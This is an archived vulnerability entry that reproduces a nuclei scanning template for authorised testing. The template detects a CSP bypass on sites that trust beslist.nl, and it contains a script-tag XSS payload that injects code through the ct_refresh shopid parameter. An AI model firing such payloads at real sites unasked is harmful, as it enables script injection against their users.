---
title: 'beslist-csp-bypass: Content-Security-Policy Bypass - beslist.nl'
cve: ''
severity: 中危
type: ''
vendor: ''
product: beslist
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/beslist-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Z0qB1xaDBGqEnC0g2ZLOm1-lL6XxISLnkJFNVXlYI3EepAQH7dm0lh3cmrQBCwAun80OC8zWsQ2lGoXckJ6uImmxBo9JQ_Ygeov0gwtWQrY
references:
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://cspbypass.com/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
---

# beslist-csp-bypass: Content-Security-Policy Bypass - beslist.nl

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z0qB1xaDBGqEnC0g2ZLOm1-lL6XxISLnkJFNVXlYI3EepAQH7dm0lh3cmrQBCwAun80OC8zWsQ2lGoXckJ6uImmxBo9JQ_Ygeov0gwtWQrY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：beslist
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: beslist-csp-bypass

info:
  name: Content-Security-Policy Bypass - beslist.nl
  author: Jaenact
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,beslist-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "beslist.nl"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: beslist_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://ct.beslist.nl/ct_refresh?shopid=%22;%0a%0dalert(1);%20//%20"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "beslist_csp_xss == true"
# digest: 4b0a00483046022100c0a7e8875f0a57db22f3e2c626e80ea0cff83098568a6c00d268e0a47af7061c022100b197f5280369940bc050b2db428d6f5cb055b0a89131b4e153f2ab580d68b3ed:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_beslist-csp-bypass-content-security-policy-bypass-beslist-nl.yaml`](../../pocs/2025/2025_beslist-csp-bypass-content-security-policy-bypass-beslist-nl.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/beslist-csp-bypass.yaml
- https://github.com/GangGreenTemperTatum/csp-auditor/blob/main/data/csp-bypass-data.tsv
- https://cspbypass.com/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
